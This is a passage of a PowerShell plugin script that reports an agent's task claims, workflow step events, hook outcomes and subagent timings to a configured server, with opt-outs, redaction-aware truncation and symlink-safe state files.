    param([string]$Key, [string]$Activity)
    if ($Key -cnotmatch '^[0-9a-f]{64}\z') { return }
    if ($Activity -cne 'after_review' -and $Activity -cne 'after_goal') { $Activity = '' }
    $dir = Get-StrideDir
    $auth = Read-HeartbeatAuth
    if (-not $auth.Url -or -not $auth.Token) { return }
    $cache = Read-HeartbeatCache
    $body = New-SessionSignalBody -Key $Key -Agent $cache.Agent -Activity $Activity -Version (Get-StridePluginVersion)
    $code = '000'
    $text = ''
    $transport = ''
    try {
        $resp = Invoke-WebRequest -Uri ($auth.Url + '/api/agent_sessions/signal') -Method Post `
            -Headers @{ Authorization = 'Bearer ' + $auth.Token } -ContentType 'application/json' `
            -Body ([Text.Encoding]::UTF8.GetBytes($body)) -UserAgent $script:StrideHeartbeatUa `
            -UseBasicParsing -TimeoutSec 2 -MaximumRedirection 0 -ErrorAction Stop
        $code = ([int]$resp.StatusCode).ToString()
        $content = $resp.Content
        if ($content -is [byte[]]) { $content = [Text.Encoding]::UTF8.GetString($content) }
        $text = [string]$content
    } catch {
        $ex = $_.Exception
        $hasResponse = $false
        try {
            if ($ex.PSObject.Properties.Match('Response').Count -gt 0 -and $null -ne $ex.Response) {
                $code = ([int]$ex.Response.StatusCode).ToString()
                $hasResponse = $true
            }
        } catch { }
        if ($hasResponse) {
            try {
                if ($_.ErrorDetails -and $_.ErrorDetails.Message) {
                    $text = [string]$_.ErrorDetails.Message
                } elseif ($ex.Response -is [System.Net.WebResponse]) {
                    $reader = New-Object System.IO.StreamReader($ex.Response.GetResponseStream())
                    $text = $reader.ReadToEnd()
                }
            } catch { }
        } else {
            $msg = [string]$ex.Message
            $transport = if ($msg -match '(?i)time(d)?[ -]?out|canceled|cancelled') { 'timeout' } else { 'transport' }
        }
    }
    $err = ''
    if ($text -match '"error"\s*:\s*"([a-z_]{1,40})"') { $err = $Matches[1] }
    if ($code -match '^2[0-9][0-9]\z') {
        Remove-Item -Force -LiteralPath (Join-Path $dir '.session-signal-404') -ErrorAction SilentlyContinue
        if ($text -notmatch '"directive"\s*:\s*null') { Write-HeartbeatLog "signal http=$code directive_ignored" }
    } elseif ($code -eq '404') {
        $marker = Join-Path $dir '.session-signal-404'
        if (-not (Test-Path -LiteralPath $marker)) {
            # Through a temp file and a rename, so a planted symlink is replaced.
            try { $null = Write-HeartbeatStamp -Stamp $marker -Value 1 } catch { }
            $e404 = if ($err) { $err } else { 'not_found' }
            Write-HeartbeatLog "signal http=404 error=$e404 (logged once)"
        }
    } elseif ($transport) {
        Write-HeartbeatLog "signal http=000 error=$transport"
    } else {
        $suffix = if ($err) { " error=$err" } else { '' }
        Write-HeartbeatLog "signal http=$code$suffix"
    }
}

# (W3261) Writes $Value to the stamp file through a temp file and a rename;
# $false when it cannot, so the caller sends nothing.
function Write-HeartbeatStamp {
    param([string]$Stamp, [long]$Value)
    $dir = Split-Path -Parent $Stamp
    $tmp = $Stamp + '.' + [guid]::NewGuid().ToString('N')
    try {
        New-Item -ItemType Directory -Force -Path $dir | Out-Null
        [IO.File]::WriteAllText($tmp, "$Value`n")
        Move-StrideStateFile -Tmp $tmp -Dest $Stamp
        return $true
    } catch {
        Remove-Item -Force -LiteralPath $tmp -ErrorAction SilentlyContinue
        return $false
    }
}

# (W3261) Starts this script again as a detached child running $ChildArgs.
# (W3273) -Name names its output files, so a step child started beside a
# heartbeat child never shares them.
function Start-HeartbeatChild {
    param([string[]]$ChildArgs, [string]$Name = 'heartbeat-child')
    $dir = Get-StrideDir
    $sp = @{
        FilePath               = (Get-Process -Id $PID).Path
        ArgumentList           = @('-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File',
            ('"' + $PSCommandPath + '"')) + $ChildArgs
        RedirectStandardOutput = (Join-Path $dir ('.' + $Name + '.out'))
        RedirectStandardError  = (Join-Path $dir ('.' + $Name + '.err'))
    }
    if ($env:OS -eq 'Windows_NT') { $sp.WindowStyle = 'Hidden' }
    # (D600) Start-Process opens these two itself, and would follow a link.
    Remove-StrideLink -Path $sp.RedirectStandardOutput
    Remove-StrideLink -Path $sp.RedirectStandardError
    Start-Process @sp | Out-Null
}

# (W3273) The workflow_steps names a skipped step event may carry: the steps the
# server accepts. after_doing and before_review are hook steps: the section
# runner reports them live as hook outcomes (W3280), so a skipped event for one
# would only contradict that.
# The reason codes are $script:StrideStepReasonCodes, the D484 guard's list.
$script:StrideStepEventNames = @('explorer', 'planner', 'implementation', 'reviewer')

# (W3273) The first $Max code points of $Text, as the server counts them and as
# jq slices: a surrogate pair is one code point, never split.
function Get-StrideCodePointPrefix {
    param([string]$Text, [int]$Max)
    $n = 0
    $i = 0
    while ($i -lt $Text.Length -and $n -lt $Max) {
        if ([char]::IsHighSurrogate($Text[$i]) -and ($i + 1) -lt $Text.Length -and [char]::IsLowSurrogate($Text[$i + 1])) {
            $i += 2
        } else {
            $i += 1
        }
        $n++
    }
    return $Text.Substring(0, $i)
}

# (W3273) The workflow_steps entries of completion payload file $Path as
# @{ Name; Dispatched; Code; Reason } records, each value $null unless it has
# the right JSON type. PowerShell 7's ConvertFrom-Json turns a string that looks
# like a date into a [datetime], which would change a reason's bytes, so 7 reads
# through System.Text.Json; 5.1's ConvertFrom-Json leaves such strings alone.
function Read-StrideWorkflowSteps {
    param([string]$Path)
    $out = New-Object System.Collections.ArrayList
    $text = [IO.File]::ReadAllText($Path, (New-Object System.Text.UTF8Encoding($false)))
    if ('System.Text.Json.JsonDocument' -as [type]) {
        $doc = [System.Text.Json.JsonDocument]::Parse($text)
        try {
            $root = $doc.RootElement
            if ($root.ValueKind -ne [System.Text.Json.JsonValueKind]::Object) { return , $out }
            $ws = $null
            $found = $false
            foreach ($p in $root.EnumerateObject()) { if ($p.Name -ceq 'workflow_steps') { $ws = $p.Value; $found = $true } }
            if (-not $found -or $ws.ValueKind -ne [System.Text.Json.JsonValueKind]::Array) { return , $out }
            foreach ($e in $ws.EnumerateArray()) {
                $rec = @{ IsObject = $false; Name = $null; Dispatched = $null; Code = $null; Reason = $null }
                if ($e.ValueKind -eq [System.Text.Json.JsonValueKind]::Object) {
                    $rec.IsObject = $true
                    foreach ($p in $e.EnumerateObject()) {
                        $k = $p.Value.ValueKind
                        $isStr = ($k -eq [System.Text.Json.JsonValueKind]::String)
                        switch -CaseSensitive ($p.Name) {
                            'name' { $rec.Name = if ($isStr) { $p.Value.GetString() } else { $null } }
                            'dispatched' { $rec.Dispatched = if ($k -eq [System.Text.Json.JsonValueKind]::False) { $false } elseif ($k -eq [System.Text.Json.JsonValueKind]::True) { $true } else { $null } }
                            'reason_code' { $rec.Code = if ($isStr) { $p.Value.GetString() } else { $null } }
                            'reason' { $rec.Reason = if ($isStr) { $p.Value.GetString() } else { $null } }
                        }
                    }
                }
                [void]$out.Add($rec)
            }
        } finally { $doc.Dispose() }
        return , $out
    }
    $obj = $text | ConvertFrom-Json
    if ($null -eq $obj -or $obj -isnot [System.Management.Automation.PSCustomObject]) { return , $out }
    $wsProp = $obj.PSObject.Properties | Where-Object { $_.Name -ceq 'workflow_steps' } | Select-Object -Last 1
    if ($null -eq $wsProp -or $wsProp.Value -isnot [array]) { return , $out }
    foreach ($e in $wsProp.Value) {
        $rec = @{ IsObject = $false; Name = $null; Dispatched = $null; Code = $null; Reason = $null }
        if ($e -is [System.Management.Automation.PSCustomObject]) {
            $rec.IsObject = $true
            foreach ($p in $e.PSObject.Properties) {
                switch -CaseSensitive ($p.Name) {
                    'name' { $rec.Name = if ($p.Value -is [string]) { $p.Value } else { $null } }
                    'dispatched' { $rec.Dispatched = if ($p.Value -is [bool]) { $p.Value } else { $null } }
                    'reason_code' { $rec.Code = if ($p.Value -is [string]) { $p.Value } else { $null } }
                    'reason' { $rec.Reason = if ($p.Value -is [string]) { $p.Value } else { $null } }
                }
            }
        }
        [void]$out.Add($rec)
    }
    return , $out
}

# (W3273) The skipped events for completion payload file $Path, joined by
# commas, or '': the bash twin's stride_step_skipped_events, byte for byte. One
# per workflow_steps entry with dispatched false whose name is an accepted step,
# in payload order, at most 19; keys step, state, reason_code (one of the six
# codes only), reason (a string only, cut by Get-StrideWordCut).
function Get-StrideSkippedStepEvents {
    param([string]$Path)
    if (-not $Path -or -not (Test-Path -LiteralPath $Path -PathType Leaf)) { return '' }
    $steps = $null
    try { $steps = Read-StrideWorkflowSteps -Path $Path } catch { return '' }
    $events = New-Object System.Collections.ArrayList
    foreach ($r in $steps) {
        if ($events.Count -ge 19) { break }
        if (-not $r.IsObject -or $r.Dispatched -ne $false -or $null -eq $r.Dispatched) { continue }
        if ($null -eq $r.Name -or -not ($script:StrideStepEventNames -ccontains $r.Name)) { continue }
        $ev = '{"step":"' + $r.Name + '","state":"skipped"'
        if ($null -ne $r.Code -and ($script:StrideStepReasonCodes -ccontains $r.Code)) { $ev += ',"reason_code":"' + $r.Code + '"' }
        if ($null -ne $r.Reason) {
            # (D600) Left out when no whole word fits: half a secret would pass
            # the server's redaction.
            $cut = Get-StrideWordCut -Text $r.Reason
            if ($cut -or -not $r.Reason) { $ev += ',"reason":' + (ConvertTo-StrideJsonString -Text $cut) }
        }
        [void]$events.Add($ev + '}')
    }
    return ($events -join ',')
}

# (W3273) Creates the sent marker for step $Step of task $TaskId, claim
# $ClaimId; $false when it already exists, so of two racing tool calls only one
# sends the step. A planted link counts as existing.
function New-StrideStepMarker {
    param([string]$TaskId, [string]$ClaimId, [string]$Step)
    try {
        $dir = Get-StrideDir
        New-Item -ItemType Directory -Force -Path $dir | Out-Null
        $m = Join-Path $dir ('.step-sent.' + $TaskId + '.' + $ClaimId + '.' + $Step)
        return (New-StrideStateFile -Path $m)
    } catch { return $false }
}

# (W3273) Posts one step event request: the bash twin's stride_step_post, with
# the same gates in the same order. -Mode bg hands the post to a `step-send`
# child (only the claim, whose events are fixed); otherwise it is posted here,
# bounded by the 2-second limit. Never throws.
# (W3274) -Mark names the sent marker, the step by default; '-' makes none.
# -ChildExtra, an agent step's state and duration ('-' for none), travels to
# the child, which rebuilds the events from them: no free text on a command line.
# (W3280) -Review: a before_review outcome after a needs_review completion,
# which passes the completed-claim gate and whose 409 leaves no stop notice.
function Invoke-StrideStepPost {
    param([string]$Want, [string]$Step, [string]$Events, [string]$Mode, [string]$WantClaim = '',
        [string]$Mark = '', [string[]]$ChildExtra = @(), [switch]$Review)
    $c = Get-StrideStepPair -Want $Want -WantClaim $WantClaim -Review:$Review
    if ($null -eq $c) { return }
    $auth = Read-HeartbeatAuth
    if (-not $auth.Url -or -not $auth.Token) { return }
    if (-not $Mark) { $Mark = $Step }
    if ($Mark -cne '-') {
        if (-not (New-StrideStepMarker -TaskId $c.TaskId -ClaimId $c.ClaimId -Step $Mark)) { return }
    }
    if ($Mode -ceq 'bg') {
        # An agent step's child gets output files of its own, so parallel
        # dispatches never share them; a claim pruning removes them.
        $childName = 'step-child'
        if ($ChildExtra.Count -gt 0) { $childName = 'agent-child.' + $Step + '.' + [guid]::NewGuid().ToString('N') }
        Start-HeartbeatChild -ChildArgs (@('step-send', $c.TaskId, $c.ClaimId, $Step) + $ChildExtra) -Name $childName
        return
    }
    # A step post names no agent (the heartbeat already does): it carries the
    # claim id, the events and the plugin version only.
    $body = New-HeartbeatBody -ClaimId $c.ClaimId -Agent '' -Version (Get-StridePluginVersion) -Events $Events
    # (W3280) The foreground posts of one hook run share one 2-second budget:
    # each may take the whole seconds left of it (at most 2), and once less
    # than one second is left the run posts no more steps, as in the bash twin.
    $left = [int][math]::Floor((2000 - $script:StrideActivitySpentMs) / 1000)
    if ($left -gt 2) { $left = 2 }
    Invoke-StrideActivityPost -TaskId $c.TaskId -ClaimId $c.ClaimId -Body $body -Url $auth.Url -Token $auth.Token `
        -Label $Step -NoNotice:$Review -TimeoutSec $left
    $script:StrideActivitySpentMs += $script:StrideLastPostMs
    if ((2000 - $script:StrideActivitySpentMs) -lt 1000) { $script:StrideActivityDown = $true }
}

# (W3280) The gates every step post passes, in the bash twin's
# stride_step_gate order: a .stride.md, no env opt-out, no post earlier in
# this hook run that got no answer or used up the 2-second budget, an env cache with numeric task and claim ids
# matching -Want and -WantClaim when given, a pair no 409 stopped and (unless
# -Review) no completion recorded, no file opt-out, and an auth file with a URL
# and token. Returns the cache's TaskId and ClaimId, or $null. Never throws.
function Get-StrideStepPair {
    param([string]$Want = '', [string]$WantClaim = '', [switch]$Review)
    if (-not (Test-Path -LiteralPath $StrideMd -PathType Leaf)) { return $null }
    if (Test-StrideLiveReportingEnvOff) { return $null }
    if ($script:StrideActivityDown) { return $null }
    if (-not (Test-Path -LiteralPath $EnvCache -PathType Leaf)) { return $null }
    $c = Read-HeartbeatCache
    if ($c.TaskId -notmatch '^[0-9]{1,18}\z' -or $c.ClaimId -notmatch '^[0-9]{1,18}\z') { return $null }
    if ($Want -and $Want -cne $c.TaskId) { return $null }
    if ($WantClaim -and $WantClaim -cne $c.ClaimId) { return $null }
    $dir = Get-StrideDir
    $pair = $c.TaskId + ':' + $c.ClaimId
    $files = @('.heartbeat-stopped', '.heartbeat-completed')
    if ($Review) { $files = @('.heartbeat-stopped') }
    foreach ($f in $files) {
        $pf = Join-Path $dir $f
        if (Test-Path -LiteralPath $pf -PathType Leaf) {
            $seen = ''
            try { $seen = ([IO.File]::ReadAllText($pf) -split "`n")[0] } catch { }
            if ($seen -ceq $pair) { return $null }
        }
    }
    if (Test-StrideLiveReportingFileOff) { return $null }
    $auth = Read-HeartbeatAuth
    if (-not $auth.Url -or -not $auth.Token) { return $null }
    return $c
}

# (W3273) The `step-send` child: posts the claim step the parent already
# gated and marked. Only the claim travels this way, so no free text is ever
# on a command line. Always returns; never throws.
# (W3274) Or an agent step: explorer, planner or reviewer, state started or
# finished, and a duration of up to 2147483647 ms or '-' for none, each
# checked here again and rebuilt into the event.
function Send-StrideStepChild {
    param([string]$TaskId, [string]$ClaimId, [string]$Step, [string]$State = '', [string]$Dur = '')
    if ($TaskId -notmatch '^[0-9]{1,18}\z' -or $ClaimId -notmatch '^[0-9]{1,18}\z') { return }
    $events = ''
    if ($Step -ceq 'claim') {
        $events = '{"step":"claim","state":"finished"}'
    } elseif (@('explorer', 'planner', 'reviewer') -ccontains $Step -and @('started', 'finished') -ccontains $State) {
        $ms = ''
        if ($Dur -cne '-') {
            if ($Dur -cnotmatch '^[0-9]{1,10}\z' -or [long]$Dur -gt 2147483647) { return }
            $ms = [string][long]$Dur
        }
        if ($State -ceq 'started' -and $ms) { return }
        $events = New-StrideAgentStepEvent -Step $Step -State $State -DurationMs $ms
    } else { return }
    $auth = Read-HeartbeatAuth
    if (-not $auth.Url -or -not $auth.Token) { return }
    $body = New-HeartbeatBody -ClaimId $ClaimId -Agent '' -Version (Get-StridePluginVersion) `
        -Events $events
    Invoke-StrideActivityPost -TaskId $TaskId -ClaimId $ClaimId -Body $body -Url $auth.Url -Token $auth.Token -Label $Step
}

# (W3273) After a successful claim: {step: claim, state: finished}, in the
# background. Sent markers of any other task:claim pair are removed first.
# (W3274) So are the dispatch stamps of any other pair, and every agent step
# child's output files.
function Invoke-StrideStepClaim {
    param([string]$TaskId, [string]$ClaimId)
    if ($TaskId -notmatch '^[0-9]{1,18}\z' -or $ClaimId -notmatch '^[0-9]{1,18}\z') { return }
    $dir = Get-StrideDir
    if (Test-Path -LiteralPath $dir -PathType Container) {
        $keep = '.step-sent.' + $TaskId + '.' + $ClaimId + '.'
        foreach ($m in [IO.Directory]::GetFiles($dir, '.step-sent.*')) {
            if (-not ([IO.Path]::GetFileName($m)).StartsWith($keep, [StringComparison]::Ordinal)) {
                Remove-Item -Force -LiteralPath $m -ErrorAction SilentlyContinue
            }
        }
        $keepStamp = '.agent-step.' + $TaskId + '.' + $ClaimId + '.'
        foreach ($m in [IO.Directory]::GetFiles($dir, '.agent-step.*')) {
            if (-not ([IO.Path]::GetFileName($m)).StartsWith($keepStamp, [StringComparison]::Ordinal)) {
                Remove-Item -Force -LiteralPath $m -ErrorAction SilentlyContinue
            }
        }
        foreach ($m in [IO.Directory]::GetFiles($dir, '.agent-child.*')) {
            Remove-Item -Force -LiteralPath $m -ErrorAction SilentlyContinue
        }
        # (W3280) And the hook outcome attempt files of any other pair, so a
        # new claim counts its attempts from 1 again.
        $keepAttempt = '.hook-attempt.' + $TaskId + '.' + $ClaimId + '.'
        foreach ($m in [IO.Directory]::GetFiles($dir, '.hook-attempt.*')) {
            if (-not ([IO.Path]::GetFileName($m)).StartsWith($keepAttempt, [StringComparison]::Ordinal)) {
                Remove-Item -Force -LiteralPath $m -ErrorAction SilentlyContinue
            }
        }
        # (W3378) And its waiting records, with every worker's output files.
        $waitPair = $TaskId + '.' + $ClaimId
        foreach ($m in [IO.Directory]::GetFiles($dir, '.user-wait*')) {
            $n = [IO.Path]::GetFileName($m)
            if ($n.StartsWith('.user-wait.' + $waitPair + '.', [StringComparison]::Ordinal)) { continue }
            if (@(('.user-wait-on.' + $waitPair), ('.user-wait-lock.' + $waitPair), ('.user-wait-refused.' + $waitPair)) -ccontains $n) { continue }
            Remove-Item -Force -LiteralPath $m -ErrorAction SilentlyContinue
        }
    }
    Invoke-StrideStepPost -Want $TaskId -Step 'claim' -Events '{"step":"claim","state":"finished"}' -Mode 'bg' -WantClaim $ClaimId
}

# (W3273) Just before a completion goes out, once after_doing passed: complete
# started and the skipped events from payload file $PayloadFile, in one
# request, in the foreground so it lands while the claim is still held.
function Invoke-StrideStepComplete {
    param([string]$TaskId, [string]$PayloadFile)
    # A completion URL with no numeric task id (an identifier or a variable)
    # cannot be matched to the cached claim, so it sends nothing.
    if ($TaskId -cnotmatch '^[0-9]+$') { return }
    $events = '{"step":"complete","state":"started"}'
    $skipped = Get-StrideSkippedStepEvents -Path $PayloadFile
    if ($skipped) { $events += ',' + $skipped }
    Invoke-StrideStepPost -Want $TaskId -Step 'complete' -Events $events -Mode 'fg'
}

# --- (W3280) Hook outcomes ---------------------------------------------------
# The bash twin's stride_hook_outcome_*, gate for gate and byte for byte. While
# the claim is held, the after_doing section and (on a needs_review completion)
# the before_review section report {step, state: started, attempt} before the
# first command, {state: finished, attempt, duration_ms} when every command
# passed, and {state: failed, attempt, duration_ms[, reason_code: timed_out],
# failed_command} on the command that failed or ran out of budget, posted
# before the hook returns its failure. Every post is in the foreground, and the
# foreground posts of one hook run share one 2-second budget: the first that
# gets no answer, or leaves less than a second of it, stops the rest for this
# hook run. Never stdout, stderr or any output: the command line only, cut to
# at most 200 code points at a word boundary. Nothing here changes the hook's
# exit code or output.

# A duration as the server takes it: a whole number from 0 to 2147483647.
function ConvertTo-StrideOutcomeMs {
    param($Value)
    $v = [string]$Value
    if ($v -cnotmatch '^[0-9]+\z') { return '0' }
    $v = $v.TrimStart('0')
    if (-not $v) { return '0' }
    if ($v.Length -gt 10 -or [long]$v -gt 2147483647) { return '2147483647' }
    return $v
}

# A failing command or a skip reason as an event sends it, the bash twin's
# word_cut: a text over 200 code points keeps its first 200 back to the end of the last whole
# word in them (a word being a run with no space, tab, CR or LF), so a token
# straddling the cut is dropped whole rather than sent in part, where the
# server's redaction could no longer recognise it. '' when no whole word is left.
function Get-StrideWordCut {
    param([string]$Text)
    $p = Get-StrideCodePointPrefix -Text $Text -Max 200
    if ($p.Length -lt $Text.Length) {
        if ($Text.Substring($p.Length, 1) -cnotmatch '^[ \t\r\n]') { $p = $p -creplace '[^ \t\r\n]+\z', '' }
        $p = $p -creplace '[ \t\r\n]+\z', ''
    }
    return $p
}

# One outcome event, keys in the bash twin's fixed order: step, state,
# attempt, duration_ms, reason_code, failed_command.
function New-StrideHookOutcomeEvent {
    param([string]$Step, [string]$State, [string]$Attempt, $DurationMs = 0, [bool]$TimedOut = $false,
        [string]$Command = '')
    $ev = '{"step":"' + $Step + '","state":"' + $State + '","attempt":' + $Attempt
    if ($State -cne 'started') { $ev += ',"duration_ms":' + (ConvertTo-StrideOutcomeMs -Value $DurationMs) }
    if ($State -ceq 'failed') {
        if ($TimedOut) { $ev += ',"reason_code":"timed_out"' }
        $cut = ''
        if ($Command) { $cut = Get-StrideWordCut -Text $Command }
        if ($cut) { $ev += ',"failed_command":' + (ConvertTo-StrideJsonString $cut) }
    }
    return $ev + '}'
}

# The next attempt number for hook $Hook of the pair: the first n from 1 whose
# .stride/.hook-attempt.<task>.<claim>.<hook>.<n> this call creates
# (CreateNew, so racing runs get different numbers). '' when .stride/ is
# unusable, and then nothing is posted.
function New-StrideHookAttempt {
    param([string]$TaskId, [string]$ClaimId, [string]$Hook)
    $dir = Get-StrideDir
    try { New-Item -ItemType Directory -Force -Path $dir | Out-Null } catch { return '' }
    for ($n = 1; $n -le 999; $n++) {
        $f = Join-Path $dir ('.hook-attempt.' + $TaskId + '.' + $ClaimId + '.' + $Hook + '.' + $n)
        if (New-StrideStateFile -Path $f) { return [string]$n }
        if (-not (Test-Path -LiteralPath $f) -and -not (Test-StrideLink -Path $f)) { return '' }
    }
    return ''
}

# Before section $Section's first command: decides whether this run reports,
# takes the attempt number and posts started.
function Start-StrideHookOutcome {
    param([string]$Section)
    $script:StrideOutcome = $null
    if ($HookName -cne $Section) { return }
    if ($null -eq $StrideRoute -or $StrideRoute.Endpoint -cne 'complete') { return }
    $want = ''
    $review = $false
    if ($Phase -ceq 'pre' -and $Section -ceq 'after_doing') {
        $want = [string]$StrideRoute.TaskId
    } elseif ($Phase -ceq 'post' -and $Section -ceq 'before_review') {
        $want = [string]$script:StrideReviewHeldTid
        $review = $true
    } else { return }
    if ($want -cnotmatch '^[0-9]+\z') { return }
    $c = Get-StrideStepPair -Want $want -Review:$review
    if ($null -eq $c) { return }
    $attempt = New-StrideHookAttempt -TaskId $c.TaskId -ClaimId $c.ClaimId -Hook $Section
    if (-not $attempt) { return }
    $script:StrideOutcome = @{ Step = $Section; TaskId = $c.TaskId; ClaimId = $c.ClaimId; Attempt = $attempt; Review = $review }
    $ev = New-StrideHookOutcomeEvent -Step $Section -State 'started' -Attempt $attempt
    Invoke-StrideStepPost -Want $c.TaskId -Step $Section -Events $ev -Mode 'fg' -WantClaim $c.ClaimId -Mark '-' -Review:$review
}

# After section $Section ended: finished, or with -Failed, failed with the
# budget flag and the command. Only the run Start-StrideHookOutcome began
# reports, once.
function Complete-StrideHookOutcome {
    param([string]$Section, $DurationMs, [switch]$Failed, [bool]$TimedOut = $false, [string]$Command = '')
    $o = $script:StrideOutcome
    if ($null -eq $o -or $o.Step -cne $Section) { return }
    $script:StrideOutcome = $null
    if ($Failed) {
        $ev = New-StrideHookOutcomeEvent -Step $Section -State 'failed' -Attempt $o.Attempt -DurationMs $DurationMs `
            -TimedOut $TimedOut -Command $Command
    } else {
        $ev = New-StrideHookOutcomeEvent -Step $Section -State 'finished' -Attempt $o.Attempt -DurationMs $DurationMs
    }
    Invoke-StrideStepPost -Want $o.TaskId -Step $Section -Events $ev -Mode 'fg' -WantClaim $o.ClaimId -Mark '-' -Review:$o.Review
}

# --- (W3274) Explorer, planner and reviewer step events ----------------------
# hooks.json runs `agent-step` before and `agent-step-post` after every Agent
# tool call: the bash twin's stride_agent_step_main, gate for gate and byte for
# byte. While a task is claimed, a dispatch of stride:task-explorer, of the
# generic Plan subagent (the planner) or of stride:task-reviewer posts
# {step, state: started} before and {state: finished, duration_ms} after. Any
# other subagent type, or a dispatch with no claimed task, posts nothing.
#
# This path reads stdin, which carries the Agent tool's prompt and description:
# it takes only tool_input.subagent_type and the top-level tool_use_id, each
# only as a string in its charset, and nothing else leaves the parser.
# tool_use_id is only a local file key: it is never sent.

# The step a subagent type reports, or '' for any other type: exact,
# case-sensitive matches only.
function Get-StrideAgentStepName {
    param([string]$Type)
    switch -CaseSensitive ($Type) {
        'stride:task-explorer' { return 'explorer' }
        'Plan' { return 'planner' }
        'stride:task-reviewer' { return 'reviewer' }
    }
    return ''
}

# One agent step event, the bash twin's stride_agent_step_events: step,
# state, and duration_ms only when given.
function New-StrideAgentStepEvent {
    param([string]$Step, [string]$State, [string]$DurationMs = '')
    $ev = '{"step":"' + $Step + '","state":"' + $State + '"'
    if ($DurationMs) { $ev += ',"duration_ms":' + $DurationMs }
    return $ev + '}'
}

# @{ Type; Key } from hook input text $Text, each '' unless it is a string in
# its charset. PowerShell 7 reads through System.Text.Json, so a string that
# looks like a date stays a string, as jq reads it; 5.1's ConvertFrom-Json
# leaves such strings alone.
function Read-StrideAgentStepInput {
    param([string]$Text)
    $r = @{ Type = ''; Key = '' }
    $type = $null
    $key = $null
    if ('System.Text.Json.JsonDocument' -as [type]) {
        $doc = [System.Text.Json.JsonDocument]::Parse($Text)
        try {
            $root = $doc.RootElement
            if ($root.ValueKind -ne [System.Text.Json.JsonValueKind]::Object) { return $r }
            foreach ($p in $root.EnumerateObject()) {
                if ($p.Name -ceq 'tool_use_id') {
                    $key = if ($p.Value.ValueKind -eq [System.Text.Json.JsonValueKind]::String) { $p.Value.GetString() } else { $null }
                } elseif ($p.Name -ceq 'tool_input') {
                    $type = $null
                    if ($p.Value.ValueKind -eq [System.Text.Json.JsonValueKind]::Object) {
                        foreach ($q in $p.Value.EnumerateObject()) {
                            if ($q.Name -ceq 'subagent_type') {
                                $type = if ($q.Value.ValueKind -eq [System.Text.Json.JsonValueKind]::String) { $q.Value.GetString() } else { $null }
                            }
                        }
                    }
                }
            }
        } finally { $doc.Dispose() }
    } else {
        $obj = $Text | ConvertFrom-Json
        if ($obj -isnot [System.Management.Automation.PSCustomObject]) { return $r }
        $kp = $obj.PSObject.Properties | Where-Object { $_.Name -ceq 'tool_use_id' } | Select-Object -Last 1
        if ($null -ne $kp -and $kp.Value -is [string]) { $key = $kp.Value }
        $tp = $obj.PSObject.Properties | Where-Object { $_.Name -ceq 'tool_input' } | Select-Object -Last 1
        if ($null -ne $tp -and $tp.Value -is [System.Management.Automation.PSCustomObject]) {
            $sp = $tp.Value.PSObject.Properties | Where-Object { $_.Name -ceq 'subagent_type' } | Select-Object -Last 1
            if ($null -ne $sp -and $sp.Value -is [string]) { $type = $sp.Value }
        }
    }
    if ($type -is [string] -and $type -cmatch '^[A-Za-z0-9:_.-]{1,64}\z') { $r.Type = $type }
    if ($key -is [string] -and $key -cmatch '^[A-Za-z0-9_-]{1,64}\z') { $r.Key = $key }
    return $r
}

# -Mode pre or post. Every cheap gate runs before stdin is read; Invoke-
# StrideStepPost then applies all of its own gates again. Never throws.
function Invoke-StrideAgentStep {
    param([string]$Mode)
    if (-not (Test-Path -LiteralPath $StrideMd -PathType Leaf)) { return }
    if (Test-StrideLiveReportingEnvOff) { return }
    if (-not (Test-Path -LiteralPath $EnvCache -PathType Leaf)) { return }
    $c = Read-HeartbeatCache
    if ($c.TaskId -notmatch '^[0-9]{1,18}\z' -or $c.ClaimId -notmatch '^[0-9]{1,18}\z') { return }
    $dir = Get-StrideDir
    $pair = $c.TaskId + ':' + $c.ClaimId
    foreach ($f in @('.heartbeat-stopped', '.heartbeat-completed')) {
        $pf = Join-Path $dir $f
        if (Test-Path -LiteralPath $pf -PathType Leaf) {
            $seen = ''
            try { $seen = ([IO.File]::ReadAllText($pf) -split "`n")[0] } catch { }
            if ($seen -ceq $pair) { return }
        }
    }
    if (Test-StrideLiveReportingFileOff) { return }
    if (-not [Console]::IsInputRedirected) { return }
    $text = ''
    try {
        $reader = New-Object System.IO.StreamReader([Console]::OpenStandardInput(), (New-Object System.Text.UTF8Encoding($false)))
        $text = $reader.ReadToEnd()
    } catch { return }
    if (-not $text) { return }
    $in = $null
    try { $in = Read-StrideAgentStepInput -Text $text } catch { return }
    $text = $null
    $step = Get-StrideAgentStepName -Type $in.Type
    if (-not $step) { return }
    $key = if ($in.Key) { $in.Key } else { '_' }
    $stamp = Join-Path $dir ('.agent-step.' + $c.TaskId + '.' + $c.ClaimId + '.' + $step + '.' + $key)
    if ($Mode -ceq 'pre') {
        # The start stamp, written before the post. Without a tool_use_id the
        # last start wins and no sent marker is made.
        [void](Write-HeartbeatStamp -Stamp $stamp -Value ([DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()))
        $mark = if ($key -ceq '_') { '-' } else { $step + '-s-' + $key }
        Invoke-StrideStepPost -Want $c.TaskId -Step $step -Events (New-StrideAgentStepEvent -Step $step -State 'started') `
            -Mode 'bg' -WantClaim $c.ClaimId -Mark $mark -ChildExtra @('started', '-')
        return
    }
    # Take the stamp with a rename, so of two racing posts only one reads it.
    $start = ''
    try {
        $it = Get-Item -LiteralPath $stamp -Force -ErrorAction Stop
        if (-not ($it.Attributes -band [IO.FileAttributes]::ReparsePoint) -and -not $it.PSIsContainer) {
            $taken = $stamp + '.taken.' + $PID
            [IO.File]::Move($stamp, $taken)
            try { $start = ([IO.File]::ReadAllText($taken) -split "`n")[0] } catch { $start = '' }
            Remove-Item -Force -LiteralPath $taken -ErrorAction SilentlyContinue
        }
    } catch { $start = '' }
    $start = $start.TrimEnd("`r")
    $dur = ''
    if ($start -cmatch '^[0-9]{1,15}\z') {
        # The server takes 0..2147483647: a clock step back reads 0.
        $d = [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds() - [long]$start
        if ($d -lt 0) { $d = 0 }
        if ($d -gt 2147483647) { $d = 2147483647 }
        $dur = [string]$d
    }
    # No start stamp (a lost PreToolUse): finished with no duration.
    $mark = if ($key -ceq '_') { '-' } else { $step + '-f-' + $key }
    $childDur = if ($dur) { $dur } else { '-' }
    Invoke-StrideStepPost -Want $c.TaskId -Step $step -Events (New-StrideAgentStepEvent -Step $step -State 'finished' -DurationMs $dur) `
        -Mode 'bg' -WantClaim $c.ClaimId -Mark $mark -ChildExtra @('finished', $childDur)
}

# The foreground half: decide, stamp, spawn the child, return. -Activity, the
# hook section running now, is passed only by the between-commands call; the
# `heartbeat` phases pass none, so an inherited HOOK_NAME never names one.
